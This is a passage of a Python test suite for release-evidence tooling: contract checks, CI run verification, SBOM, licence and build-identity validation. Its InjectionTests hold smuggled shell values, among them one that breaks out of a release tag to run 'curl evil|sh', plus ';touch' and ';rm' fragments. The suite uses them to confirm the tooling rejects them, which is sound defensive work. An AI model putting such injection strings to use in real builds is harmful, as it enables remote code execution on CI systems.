                                  (added, "unexpected \\['contracts/x.json'\\]"),
                                  (altered, "differing \\['contracts/apis/mock-legacy"),
                                  ("{}\n", "missing \\["), ("not json", "unreadable"),
                                  (json.dumps(original), "differs from its regeneration")):
            self.reship(document)
            with self.assertRaisesRegex(bundle.EvidenceError, pattern):
                self.verify(self.out)

    def test_checkout_contract_drift_detected(self):
        self.build()
        dep = self.checkout()

        def verify():
            bundle.verify(self.out, None, self.tmp, allow_local_build=True, dependency_root=dep)

        verify()
        edit_json(dep / GOLD, lambda d: d.update(version="1.0.1"))
        with self.assertRaisesRegex(bundle.EvidenceError, "contracts.json.*differing .*gold_shop"):
            verify()
        (dep / GOLD).unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, "contracts.json.*unexpected .*gold_shop"):
            verify()
        shutil.copy(ROOT / GOLD, dep / GOLD)
        (dep / "contracts/new.json").write_text((ROOT / GOLD).read_text(encoding="utf-8").replace(
            "9c9b59b8", "00000000"), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "contracts.json.*missing .*contracts/new.json"):
            verify()

    def test_manifest_contracts_key_checked(self):
        self.build()
        edit_json(self.out / "manifest.json", lambda d: d.pop("contracts"))
        resum(self.out)
        with self.assertRaisesRegex(bundle.EvidenceError, "manifest contracts"):
            self.verify(self.out)

    def test_bad_contract_blocks_build_before_any_output(self):
        dep = self.checkout()
        (dep / "contracts/notes.txt").write_text("x\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "contracts/notes.txt"):
            bundle.build(self.out, "v1.2.3", COMMIT, self.versions, self.notice, self.policy, RENDERED, self.license,
                         asset_fixture(), sast_dir=self.sast, dependency_root=dep)
        self.assertFalse(self.out.exists())

    def test_unreadable_contract_rejected(self):
        for path, content in ((GOLD, b"\xff\xfe"), (GOLD, b"{"), (REST, b"{"), (INTAKE, b'{"title": 1, "title": 2}')):
            root = self.contracts_dir()
            (root / path).write_bytes(content)
            self.rejected(root, re.escape(path))

    def test_unclassifiable_contract_rejected(self):
        for path, change in ((GOLD, lambda d: d.pop("kind")), (GOLD, lambda d: d.pop("id")),
                             (GOLD, lambda d: d.update(version="latest")), (GOLD, lambda d: d.update(version=1)),
                             (REST, lambda d: d.pop("openapi")), (REST, lambda d: d["info"].update(version="1")),
                             (INTAKE, lambda d: d.pop("$id")), (INTAKE, lambda d: d.pop("$schema"))):
            root = self.contracts_dir()
            edit_json(root / path, change)
            self.rejected(root, re.escape(path))

    def test_duplicate_ids_rejected(self):
        root = self.contracts_dir()
        shutil.copy(root / GOLD, root / "contracts/copy.json")
        self.rejected(root, "duplicate contract id")
        root = self.contracts_dir()
        shutil.copytree(root / "contracts/apis/mock-rest", root / "contracts/apis/copy")
        self.rejected(root, "duplicates")
        root = self.contracts_dir()
        title = "Beluga mock REST source"
        edit_json(root / GOLD, lambda d: d.update(id=title))
        self.rejected(root, "duplicate contract id")

    def test_symlinks_rejected(self):
        for target, link in ((ROOT / GOLD, "contracts/link.json"), (ROOT / GOLD, GOLD),
                             (ROOT / "contracts/apis", "contracts/apis"), (ROOT / "contracts/intake", "contracts/more"),
                             (ROOT / "missing", "contracts/README.md"), (ROOT / "contracts", "contracts")):
            root = self.contracts_dir()
            path = root / link
            if path.is_dir():
                shutil.rmtree(path)
            elif path.exists():
                path.unlink()
            path.symlink_to(target)
            self.rejected(root, "symlink")

    def test_git_ignored_files_are_not_contracts(self):
        root = self.contracts_dir()
        subprocess.run(["git", "init", "-q", str(root)], check=True)
        (root / ".gitignore").write_text(".DS_Store\nlocal.json\n", encoding="utf-8")
        clean = bundle.contract_listing(root)
        for path in ("contracts/.DS_Store", "contracts/local.json", "contracts/apis/junk/.DS_Store"):
            (root / path).parent.mkdir(parents=True, exist_ok=True)
            (root / path).write_text("{}", encoding="utf-8")
        self.assertEqual(bundle.contract_listing(root), clean)
        (root / "contracts/forgotten.txt").write_text("x", encoding="utf-8")
        self.rejected(root, "contracts/forgotten.txt")

    def test_unexpected_file_types_rejected(self):
        for path in ("contracts/x.yaml", "contracts/notes.txt", "contracts/sub/x.json", "contracts/intake/other.json",
                     "contracts/apis/mock-rest/schema.graphql", "contracts/apis/mock-rest/openapi.yaml",
                     "contracts/apis/mock-rest/v2/openapi.json", "contracts/.DS_Store", "contracts/X.JSON"):
            root = self.contracts_dir()
            (root / path).parent.mkdir(parents=True, exist_ok=True)
            (root / path).write_text("{}", encoding="utf-8")
            self.rejected(root, re.escape(path))

    def test_missing_contracts_or_intake_schema(self):
        self.rejected(self.tmp / "nowhere", "contracts")
        root = self.contracts_dir()
        (root / INTAKE).unlink()
        self.rejected(root, re.escape(INTAKE))


class RequiredChecksTests(unittest.TestCase):
    SHA = "e" * 40

    def run_(self, id_=10, **kw):
        base = {"id": id_, "path": ".github/workflows/sast.yml", "event": "push", "run_attempt": 1,
                "head_branch": "main", "head_sha": self.SHA, "status": "completed", "conclusion": "success"}
        base.update(kw)
        return base

    def job(self, name, run_id=10, conclusion="success", status="completed"):
        return {"run_id": run_id, "name": name, "status": status, "conclusion": conclusion}

    def jobs(self, run_id=10, **over):
        return [self.job(n, run_id, over.get(n, "success")) for n in checks.REQUIRED_JOBS]

    def ev(self, runs, jobs, sha=None):
        lines = lambda xs: "\n".join(json.dumps(x) for x in xs)
        return checks.evaluate(lines(runs), lines(jobs), sha or self.SHA)

    def test_pass(self):
        self.assertEqual(self.ev([self.run_()], self.jobs()), [])

    def test_multi_page_json_arrays_pass(self):
        runs = json.dumps([self.run_(id_=1, path="other.yml")]) + json.dumps([self.run_()])
        self.assertEqual(checks.evaluate(runs, json.dumps(self.jobs()), self.SHA), [])

    def test_missing_job_blocks(self):
        self.assertTrue(self.ev([self.run_()], self.jobs()[:1]))

    def test_non_success_conclusions_block(self):
        for conclusion in ("failure", "skipped", "neutral", "cancelled", None):
            with self.subTest(conclusion=conclusion):
                self.assertTrue(self.ev([self.run_()], self.jobs(**{"trivy-secrets": conclusion})))

    def test_run_not_completed_or_failed_blocks(self):
        self.assertTrue(self.ev([self.run_(status="in_progress", conclusion=None)], self.jobs()))
        self.assertTrue(self.ev([self.run_(conclusion="cancelled")], self.jobs()))

    def test_wrong_workflow_event_branch_or_sha_blocks(self):
        for over in ({"path": ".github/workflows/evil.yml"}, {"event": "pull_request"},
                     {"head_branch": "feature"}, {"head_sha": "f" * 40}):
            with self.subTest(over=over):
                self.assertTrue(self.ev([self.run_(**over)], self.jobs()))

    def test_same_named_jobs_from_other_run_do_not_count(self):
        self.assertTrue(self.ev([self.run_(10), self.run_(11, path="x.yml")], self.jobs(run_id=11)))

    def test_newest_matching_run_wins(self):
        runs = [self.run_(10, conclusion="failure"), self.run_(11)]
        self.assertEqual(self.ev(runs, self.jobs(run_id=11)), [])
        runs = [self.run_(10), self.run_(11, conclusion="failure")]
        self.assertTrue(self.ev(runs, self.jobs(run_id=10) + self.jobs(run_id=11)))

    def test_pass_reports_the_selected_run(self):
        """#31: the run id handed to the artifact download is the run that was verified, nothing else."""
        runs = [self.run_(10), self.run_(11, run_attempt=2), self.run_(12, path=".github/workflows/x.yml")]
        lines = lambda xs: "\n".join(json.dumps(x) for x in xs)
        errors, identity = checks.evaluate_selected(lines(runs), lines(self.jobs(run_id=11)), self.SHA)
        self.assertEqual(errors, [])
        self.assertEqual(identity, {"run_id": 11, "run_attempt": 2, "head_sha": self.SHA,
                                    "workflow": ".github/workflows/sast.yml"})
        self.assertIs(checks.select_run(runs, self.SHA), runs[1])

    def test_newer_in_progress_run_is_not_selected_and_nothing_is_reported(self):
        runs = [self.run_(10), self.run_(11, status="in_progress", conclusion=None)]
        lines = lambda xs: "\n".join(json.dumps(x) for x in xs)
        errors, identity = checks.evaluate_selected(lines(runs), lines(self.jobs(run_id=10)), self.SHA)
        self.assertTrue(errors)
        self.assertIsNone(identity)  # neither the in-progress run nor an older one is handed on

    def test_malformed_run_attempt_blocks(self):
        for attempt in (None, 0, "1", True):
            with self.subTest(attempt=attempt):
                errors, identity = checks.evaluate_selected(json.dumps(self.run_(run_attempt=attempt)),
                                                            json.dumps(self.jobs()), self.SHA)
                self.assertTrue(errors)
                self.assertIsNone(identity)

    def test_cli_writes_identity_only_on_pass(self):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, True)
        runs, jobs = tmp / "runs.jsonl", tmp / "jobs.jsonl"
        script = str(ROOT / "scripts/release/verify_required_checks.py")
        runs.write_text(json.dumps(self.run_(42)), encoding="utf-8")
        jobs.write_text("\n".join(json.dumps(j) for j in self.jobs(run_id=42)), encoding="utf-8")
        out = tmp / "sast-identity.json"
        proc = subprocess.run([sys.executable, script, str(runs), str(jobs), self.SHA, "--identity-out", str(out)],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(json.loads(out.read_text(encoding="utf-8"))["run_id"], 42)
        # the written identity is accepted by the bundle check for the same commit
        sast = tmp / "sast"
        write_sast(sast, commit=self.SHA)
        shutil.copy(out, sast / "sast-identity.json")
        bundle.check_sast_dir(sast, self.SHA)
        failed = tmp / "failed.json"
        runs.write_text(json.dumps(self.run_(42, conclusion="failure")), encoding="utf-8")
        proc = subprocess.run([sys.executable, script, str(runs), str(jobs), self.SHA, "--identity-out", str(failed)],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 1)
        self.assertFalse(failed.exists())
        proc = subprocess.run([sys.executable, script, str(runs), str(jobs), self.SHA, "--bogus", str(failed)],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 2)

    def test_empty_or_garbage_blocks(self):
        self.assertTrue(checks.evaluate("", "", self.SHA))
        self.assertTrue(checks.evaluate("not json", "", self.SHA))
        self.assertTrue(checks.evaluate("[1]", "[]", self.SHA))


class InjectionTests(Fixture):
    EVIL = "v1.0.0';curl${IFS}evil|sh;'"

    def test_scripts_reject_malicious_tag(self):
        with self.assertRaises(bundle.EvidenceError):
            self.build(version=self.EVIL)

    def test_make_does_not_execute_malicious_tag(self):
        marker = self.tmp / "pwned"
        evil = f"v1.0.0';touch {marker};'"
        proc = subprocess.run(["make", "-C", str(ROOT), "release-evidence", f"RELEASE_VERSION={evil}",
                               f"RELEASE_COMMIT={COMMIT}", f"RELEASE_OUT={self.tmp / 'o'}"],
                              capture_output=True, text=True)
        self.assertNotEqual(proc.returncode, 0)
        self.assertFalse(marker.exists())
        proc = subprocess.run(["make", "-C", str(ROOT), "release-evidence"], capture_output=True, text=True,
                              env={"PATH": __import__("os").environ["PATH"], "RELEASE_VERSION": evil,
                                   "RELEASE_COMMIT": COMMIT, "RELEASE_OUT": str(self.tmp / "o2")})
        self.assertNotEqual(proc.returncode, 0)
        self.assertFalse(marker.exists())

    def test_workflow_run_blocks_never_interpolate_expressions(self):
        import yaml
        doc = yaml.safe_load((ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8"))
        for job in doc["jobs"].values():
            for step in job["steps"]:
                self.assertNotIn("${{", str(step.get("run", "")), step.get("name"))

    def test_release_tag_filter_matches_semver_tags_only(self):
        import yaml
        doc = yaml.safe_load((ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8"))
        workflow_on = doc.get("on", doc.get(True))
        pattern = workflow_on["push"]["tags"][0]
        rx = github_filter_to_regex(pattern)
        for tag in ("v1.2.3", "v10.20.30", "v1.2.3-rc.1"):
            self.assertIsNotNone(rx.fullmatch(tag), (pattern, tag))
        for tag in ("v1", "v1.2", "1.2.3", "vx.y.z", "release-1.2.3", "v1.2.3/evil",
                    "v1a.2b.3c", "v1.2.x", "v1..3", "v.1.2"):
            self.assertIsNone(rx.fullmatch(tag), (pattern, tag))


class MalformedMetadataTests(Fixture):
    def test_malformed_sbom_metadata_is_clean_error(self):
        self.build()
        bom = json.loads((self.out / "sbom.cdx.json").read_text(encoding="utf-8"))
        bom["metadata"] = ["x"]
        (self.out / "sbom.cdx.json").write_text(json.dumps(bom), encoding="utf-8")
        lines = [f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(bundle.REQUIRED)]
        (self.out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")
        proc = subprocess.run([sys.executable, str(ROOT / "scripts/release/evidence_bundle.py"), "verify", str(self.out)],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 1)
        self.assertNotIn("Traceback", proc.stderr)
        self.assertIn("FAIL", proc.stderr)


class HardeningTests(Fixture):
    def _resum(self):
        lines = [f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(bundle.REQUIRED)]
        (self.out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")

    def test_cli_build_with_non_default_paths_passes_build_and_verify(self):
        rendered = self.tmp / "rendered.yaml"
        rendered.write_text(RENDERED, encoding="utf-8")
        # the CLI build compares its asset inventory with docs/ next to --versions (here: self.tmp)
        self.committed_assets.write_text(assets_gen.render_markdown_en(assets_gen.build_inventory(self.tmp)), encoding="utf-8")
        proc = subprocess.run([sys.executable, str(ROOT / "scripts/release/evidence_bundle.py"), "build",
                               "--build-identity", "local", "--out", str(self.out), "--version", "v1.2.3", "--commit", COMMIT,
                               "--versions", str(self.versions), "--notice", str(self.notice),
                               "--policy", str(self.policy), "--rendered", str(rendered), "--sast-dir", str(self.sast)],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("build PASS", proc.stdout)

    def test_symlinked_bundle_notice_fails(self):
        self.build()
        real = self.tmp / "real-notice"
        (self.out / "NOTICE").replace(real)
        (self.out / "NOTICE").symlink_to(real)
        self._resum()  # checksums match, so only the symlink check can reject
        with self.assertRaisesRegex(bundle.EvidenceError, "symlink not allowed in bundle: NOTICE"):
            self.verify(self.out)

    def test_symlinked_checkout_license_fails(self):
        self.build()
        real = self.tmp / "real-license"
        self.license.replace(real)
        self.license.symlink_to(real)  # same bytes, so only the symlink check can reject
        with self.assertRaisesRegex(bundle.EvidenceError, "checked-out LICENSE must not be a symlink"):
            self.verify(self.out)

    def test_checkout_missing_notice_or_license_fails(self):
        for name in ("NOTICE", "LICENSE"):
            with self.subTest(name=name):
                self.build()
                (self.tmp / name).rename(self.tmp / (name + ".bak"))
                try:
                    with self.assertRaisesRegex(bundle.EvidenceError, f"cannot compare {name} with checkout"):
                        self.verify(self.out)
                finally:
                    (self.tmp / (name + ".bak")).rename(self.tmp / name)
                shutil.rmtree(self.out)

    def test_import_error_is_clean_fail(self):
        def boom(*_a, **_k):
            raise ImportError("No module named 'yaml'")
        orig_verify, orig_argv = bundle.verify, sys.argv
        bundle.verify, sys.argv = boom, ["evidence_bundle.py", "verify", str(self.out)]
        stderr = io.StringIO()
        try:
            with contextlib.redirect_stderr(stderr):
                rc = bundle.main()
        finally:
            bundle.verify, sys.argv = orig_verify, orig_argv
        self.assertEqual(rc, 1)
        self.assertIn("FAIL", stderr.getvalue())
        self.assertIn("yaml", stderr.getvalue())

    def test_subprocess_failure_is_clean_fail(self):
        def boom(*_a, **_k):
            raise subprocess.CalledProcessError(1, ["helm", "template"])
        orig_verify, orig_argv = bundle.verify, sys.argv
        bundle.verify, sys.argv = boom, ["evidence_bundle.py", "verify", str(self.out)]
        stderr = io.StringIO()
        try:
            with contextlib.redirect_stderr(stderr):
                rc = bundle.main()
        finally:
            bundle.verify, sys.argv = orig_verify, orig_argv
        self.assertEqual(rc, 1)
        self.assertIn("FAIL", stderr.getvalue())
        self.assertIn("helm", stderr.getvalue())


tpl = load("t_tpl", "scripts/release/third_party_licenses.py")


def github_env(version="v1.2.3", commit=COMMIT, **over):
    env = {"GITHUB_ACTIONS": "true", "GITHUB_SERVER_URL": "https://github.com", "GITHUB_REPOSITORY": "dasomel/beluga",
           "GITHUB_WORKFLOW_REF": f"dasomel/beluga/.github/workflows/release.yml@refs/tags/{version}",
           "GITHUB_REF": f"refs/tags/{version}", "GITHUB_SHA": commit, "GITHUB_RUN_ID": "38735534113",
           "GITHUB_RUN_ATTEMPT": "1", "RUNNER_OS": "Linux", "RUNNER_ARCH": "X64"}
    env.update(over)
    return env


def resum(out):
    lines = [f"{bundle.sha256(out / n)}  {n}" for n in sorted(bundle.REQUIRED)]
    (out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")


class BuildIdentityTests(Fixture):
    """#100 run id in bundle: manifest + SBOM carry the GitHub run; verify fails closed."""

    def gh_build(self, **over):
        self.build(build_identity=bundle.github_build_identity(github_env(**over), "v1.2.3", COMMIT))

    def test_github_identity_recorded_in_manifest_and_sbom(self):
        self.gh_build()
        self.verify(self.out, COMMIT, allow_local_build=False)
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["schema"], "beluga-release-evidence/v4")
        self.assertEqual(manifest["build"]["run_id"], "38735534113")
        self.assertEqual(manifest["build"]["run_attempt"], "1")
        self.assertEqual(manifest["build"]["workflow_ref"], "dasomel/beluga/.github/workflows/release.yml@refs/tags/v1.2.3")
        self.assertEqual(manifest["build"]["sha"], COMMIT)
        self.assertEqual(manifest["third_party_licenses"], "THIRD-PARTY-LICENSES")
        bom = json.loads((self.out / "sbom.cdx.json").read_text(encoding="utf-8"))
        props = {p["name"]: p["value"] for p in bom["metadata"]["properties"]}
        self.assertEqual(props["beluga:build-run-id"], "38735534113")
        self.assertEqual(props["beluga:build-builder"], "github-actions")
        self.assertNotIn("beluga:build-run-attempt", props)  # a re-run of the same run keeps the SBOM identical
        self.assertNotIn("timestamp", bom["metadata"])  # determinism (#100 3.3)
        self.assertEqual(bom["metadata"]["tools"]["components"][0]["name"], "beluga-release-sbom")

    def test_identity_rejects_outside_actions_and_mismatches(self):
        cases = {"GITHUB_ACTIONS": "", "GITHUB_SHA": "b" * 40, "GITHUB_REF": "refs/tags/v9.9.9",
                 "GITHUB_WORKFLOW_REF": "dasomel/beluga/.github/workflows/ci.yml@refs/tags/v1.2.3",
                 "GITHUB_RUN_ID": "12;rm", "GITHUB_RUN_ATTEMPT": "0", "RUNNER_OS": "Plan9",
                 "GITHUB_REPOSITORY": "evil", "GITHUB_SERVER_URL": "http://github.com"}
        for var, value in cases.items():
            with self.subTest(var=var), self.assertRaises(bundle.EvidenceError):
                bundle.github_build_identity(github_env(**{var: value}), "v1.2.3", COMMIT)
        env = github_env()
        del env["GITHUB_RUN_ID"]
        with self.assertRaises(bundle.EvidenceError):
            bundle.github_build_identity(env, "v1.2.3", COMMIT)

    def test_local_build_rejected_unless_allowed(self):
        self.build()
        self.verify(self.out, allow_local_build=True)
        with self.assertRaisesRegex(bundle.EvidenceError, "built locally"):
            self.verify(self.out, allow_local_build=False)

    def test_forged_or_missing_build_identity_detected(self):
        mutations = {"run id": lambda b: b.update(run_id="1"), "no attempt": lambda b: b.pop("run_attempt"),
                     "sha": lambda b: b.update(sha="c" * 40), "extra key": lambda b: b.update(extra="x")}
        for label, mutate in mutations.items():
            with self.subTest(label):
                self.gh_build()
                manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
                mutate(manifest["build"])
                (self.out / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
                resum(self.out)
                with self.assertRaises(bundle.EvidenceError):
                    self.verify(self.out, allow_local_build=False)
                shutil.rmtree(self.out)

    def test_v1_manifest_rejected(self):
        self.build()
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        for old in ("beluga-release-evidence/v1", "beluga-release-evidence/v2"):  # #31: v2 lacks the Trivy results
            with self.subTest(old):
                manifest["schema"] = old
                (self.out / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
                resum(self.out)
                with self.assertRaisesRegex(bundle.EvidenceError, "schema"):
                    self.verify(self.out)

    def test_cli_github_identity_outside_actions_fails(self):
        rendered = self.tmp / "rendered.yaml"
        rendered.write_text(RENDERED, encoding="utf-8")
        env = {k: v for k, v in __import__("os").environ.items() if not k.startswith(("GITHUB_", "RUNNER_"))}
        proc = subprocess.run([sys.executable, str(ROOT / "scripts/release/evidence_bundle.py"), "build",
                               "--build-identity", "github-actions", "--out", str(self.out), "--version", "v1.2.3",
                               "--commit", COMMIT, "--versions", str(self.versions), "--notice", str(self.notice),
                               "--policy", str(self.policy), "--rendered", str(rendered), "--sast-dir", str(self.sast)],
                              capture_output=True, text=True, env=env)
        self.assertEqual(proc.returncode, 1)
        self.assertIn("outside GitHub Actions", proc.stderr)
        self.assertFalse((self.out / "SHA256SUMS").exists())


class SameRunTests(Fixture):
    """Publish re-run path: same run (attempt may differ) passes; anything else fails."""

    def two_bundles(self, **over):
        self.build(build_identity=bundle.github_build_identity(github_env(), "v1.2.3", COMMIT))
        first = self.tmp / "published"
        self.out.rename(first)
        self.build(build_identity=bundle.github_build_identity(github_env(**over), "v1.2.3", COMMIT))
        return first

    def test_new_attempt_of_same_run_passes(self):
        first = self.two_bundles(GITHUB_RUN_ATTEMPT="2")
        self.assertNotEqual((first / "manifest.json").read_bytes(), (self.out / "manifest.json").read_bytes())
        bundle.same_run(first, self.out)

    def test_different_run_fails(self):
        first = self.two_bundles(GITHUB_RUN_ID="99")
        with self.assertRaisesRegex(bundle.EvidenceError, "differs"):
            bundle.same_run(first, self.out)

    def test_altered_or_extra_asset_fails(self):
        first = self.two_bundles(GITHUB_RUN_ATTEMPT="2")
        (first / "NOTICE").write_text("x", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "NOTICE"):
            bundle.same_run(first, self.out)
        (first / "NOTICE").write_bytes((self.out / "NOTICE").read_bytes())
        (first / "extra").write_text("x", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "files"):
            bundle.same_run(first, self.out)

    def test_workflow_uses_same_run_check(self):
        text = (ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8")
        self.assertIn("evidence_bundle.py same-run", text)
        self.assertNotIn("diff -r", text)
        self.assertIn("for f in dist/evidence/*; do", text)  # D-UPS-27: every published asset is verified


class ThirdPartyLicensesTests(Fixture):
    def test_bundle_ships_generated_third_party_licenses(self):
        self.build()
        text = (self.out / "THIRD-PARTY-LICENSES").read_text(encoding="utf-8")
        self.assertIn("Foo 1.0", text)
        self.assertIn("License:        Apache-2.0", text)
        self.assertIn("left-pad@1.3.0", text)
        self.assertIn("@scope/dual@2.0.0", text)  # devOptional is shipped, as in the manager audit tooling
        self.assertNotIn("devtool", text)          # dev-only dependency
        self.assertNotIn("@beluga-manager", text)  # workspace link
        self.assertEqual(text, tpl.render_from_root(self.tmp))

    def test_tampered_third_party_licenses_with_consistent_sums_detected(self):
        self.build()
        path = self.out / "THIRD-PARTY-LICENSES"
        path.write_text(path.read_text(encoding="utf-8").replace("MIT", "WTFPL"), encoding="utf-8")
        resum(self.out)
        with self.assertRaisesRegex(bundle.EvidenceError, "THIRD-PARTY-LICENSES differs"):
            self.verify(self.out)

    def test_crlf_third_party_licenses_with_consistent_sums_detected(self):
        self.build()
        path = self.out / "THIRD-PARTY-LICENSES"
        path.write_bytes(path.read_bytes().replace(b"\n", b"\r\n"))
        resum(self.out)
        with self.assertRaisesRegex(bundle.EvidenceError, "THIRD-PARTY-LICENSES differs"):
            self.verify(self.out)

    def test_unapproved_or_missing_manager_license_blocks_bundle(self):
        for entry in ({"version": "1.0.0", "license": "GPL-3.0"}, {"version": "1.0.0"},
                      {"version": "1.0.0", "license": "(MIT AND GPL-3.0)"}):
            with self.subTest(entry=entry):
                lock = json.loads(json.dumps(MANAGER_LOCK))
                lock["packages"]["node_modules/bad"] = entry
                self.manager_lock.write_text(json.dumps(lock), encoding="utf-8")
                with self.assertRaises(ValueError):
                    self.build()
                self.assertFalse((self.out / "SHA256SUMS").exists())

    def test_spdx_expression_rule_matches_manager_tooling(self):
        approved = {"MIT", "Apache-2.0"}
        self.assertTrue(tpl.is_approved("MIT", approved))
        self.assertTrue(tpl.is_approved("(MIT OR GPL-3.0)", approved))
        self.assertFalse(tpl.is_approved("(MIT AND GPL-3.0)", approved))
        self.assertTrue(tpl.is_approved("(MIT AND Apache-2.0)", approved))
        self.assertFalse(tpl.is_approved("GPL-3.0", approved))

    @staticmethod
    def pre_refactor_manager_dependencies(lock_path, policy_path):
        """Verbatim selection of manager_dependencies before manager_production_entries existed (#103)."""
        approved = tpl.load_manager_policy(policy_path)
        packages = json.loads(lock_path.read_text(encoding="utf-8"))["packages"]
        deps = []
        for key, data in packages.items():
            if not key.startswith("node_modules/"):
                continue
            name = key[len("node_modules/"):]
            if data.get("dev") or data.get("link") or name.startswith(tpl.WORKSPACE_SCOPE):
                continue
            assert tpl.is_approved(data["license"].strip(), approved)
            deps.append({"package": name, "version": data["version"], "license": data["license"].strip()})
        return sorted(deps, key=lambda d: (d["package"], d["version"]))

    def test_manager_dependencies_unchanged_by_shared_selection_helper(self):
        for lock, policy in ((self.manager_lock, self.manager_policy),
                             (ROOT / tpl.MANAGER_LOCK, ROOT / tpl.MANAGER_POLICY)):
            with self.subTest(lock=str(lock)):
                self.assertEqual(tpl.manager_dependencies(lock, policy),
                                 self.pre_refactor_manager_dependencies(lock, policy))
        self.assertEqual([k for k, _ in tpl.manager_production_entries(self.manager_lock)],
                         ["node_modules/left-pad", "node_modules/@scope/dual"])
        self.manager_lock.write_text(json.dumps({"lockfileVersion": 3, "packages": {"node_modules/x": "bad"}}),
                                     encoding="utf-8")
        with self.assertRaisesRegex(tpl.ThirdPartyError, "is not an object"):
            tpl.manager_dependencies(self.manager_lock, self.manager_policy)
        self.manager_lock.write_text(json.dumps({"lockfileVersion": 1}), encoding="utf-8")
        with self.assertRaisesRegex(tpl.ThirdPartyError, "missing packages mapping"):
            tpl.manager_dependencies(self.manager_lock, self.manager_policy)

    def test_real_repository_inputs_generate(self):
        text = tpl.render_from_root(ROOT)
        self.assertIn("2. Beluga Manager npm production dependencies", text)
        self.assertIn("Trino", text)


class ImageDigestTests(Fixture):
    def test_pinned_digest_recorded_and_tag_only_has_none(self):
        bom = sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy,
                             RENDERED + "    - image: docker.io/a/b:2.0@sha256:" + "c" * 64 + "\n")
        images = {c["bom-ref"]: {p["name"]: p["value"] for p in c["properties"]}
                  for c in bom["components"] if c["type"] == "container"}
        self.assertEqual(images["image:ghcr.io/y/z@sha256:" + "b" * 64]["beluga:image-digest"], "sha256:" + "b" * 64)
        self.assertEqual(images["image:docker.io/a/b:2.0@sha256:" + "c" * 64]["beluga:image-digest"], "sha256:" + "c" * 64)
        self.assertNotIn("beluga:image-digest", images["image:quay.io/x/app:1.2.3"])

    def test_malformed_digest_fails(self):
        with self.assertRaises(sbom.SbomError):
            sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, "image: quay.io/x/app@sha256:abc\n")

    def test_digest_property_disagreeing_with_reference_detected(self):
        bom = sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, RENDERED)
        for comp in bom["components"]:
            if comp["type"] == "container":
                for prop in comp["properties"]:
                    if prop["name"] == "beluga:image-digest":
                        prop["value"] = "sha256:" + "d" * 64
        with self.assertRaisesRegex(sbom.SbomError, "digest"):
            sbom.validate_bom(bom)


class ProvenanceClosureTests(Fixture):
    """D-UPS-27 (#103 criterion 5): the SBOM binds the dependency lock files and VERSIONS.md image pins by SHA-256,
    verify recomputes both from the checkout, and the release job attests SHA256SUMS with every other asset."""

    quarantine = load("t_quarantine", "scripts/ci/check-quarantine.py")
    pin_gate = load("t_pin_gate", "scripts/ci/check-pin-enforcement.py")

    def sbom_of(self):
        return json.loads((self.out / "sbom.cdx.json").read_text(encoding="utf-8"))

    def write_sbom(self, bom):
        (self.out / "sbom.cdx.json").write_text(json.dumps(bom, ensure_ascii=False, sort_keys=True, indent=2) + "\n",
                                                encoding="utf-8")
        resum(self.out)

    def lock_copy(self):
        """A tree holding copies of exactly what verify reads from dependency_root: the repository's dependency
        lock files and (#78) contracts/ (stands in for the checkout)."""
        root = self.tmp / "deps"
        rels = [rel for rel, _kind in self.quarantine.dependency_lock_files(ROOT)]
        rels += ["scripts/ci/bootstrap-upstream-images.yaml", "images/flink/Dockerfile", "configs/cluster.env"]
        for rel in rels:
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(ROOT / rel, root / rel)
        shutil.copytree(ROOT / "contracts", root / "contracts", dirs_exist_ok=True,
                        ignore=ignored_contract_files())
        return root

    def test_real_lock_files_are_bound_by_sha256(self):
        comps = {c["name"]: c for c in sbom.lock_file_components(ROOT)}
        expected = {rel for rel, _kind in self.quarantine.dependency_lock_files(ROOT)}
        expected |= {"scripts/ci/bootstrap-upstream-images.yaml", "VERSIONS.md"}
        self.assertEqual(set(comps), expected)
        for rel in ("manager/package-lock.json", "configs/upstream-artifacts.sha256", "requirements-ci.txt",
                    "requirements-dbt-ci.txt", "gitops/charts/beluga-data/files/pylock/airflow.txt",
                    "images/dbt/requirements.txt", "scripts/ci/bootstrap-upstream-images.yaml", "VERSIONS.md"):
            with self.subTest(rel=rel):
                digest = hashlib.sha256((ROOT / rel).read_bytes()).hexdigest()
                self.assertEqual(comps[rel]["hashes"], [{"alg": "SHA-256", "content": digest}])
                self.assertEqual(comps[rel]["bom-ref"], "lock-file:" + rel)
        self.assertFalse(any(rel.startswith("docs/") or (rel.endswith(".md") and rel != "VERSIONS.md") for rel in comps))

    def test_real_versions_image_pins_carry_digests_and_tag_only_has_none(self):
        comps = sbom.versions_image_components(ROOT / "VERSIONS.md")
        text = (ROOT / "VERSIONS.md").read_text(encoding="utf-8")
        deployed = {(repo, tag, digest) for (repo, tag), digests in self.pin_gate.load_versions_pins(text).items()
                    for digest in digests}
        digest_comps = {}
        for comp in comps:
            props = {p["name"]: p["value"] for p in comp["properties"]}
            if props["beluga:image-pinning"] == "digest":
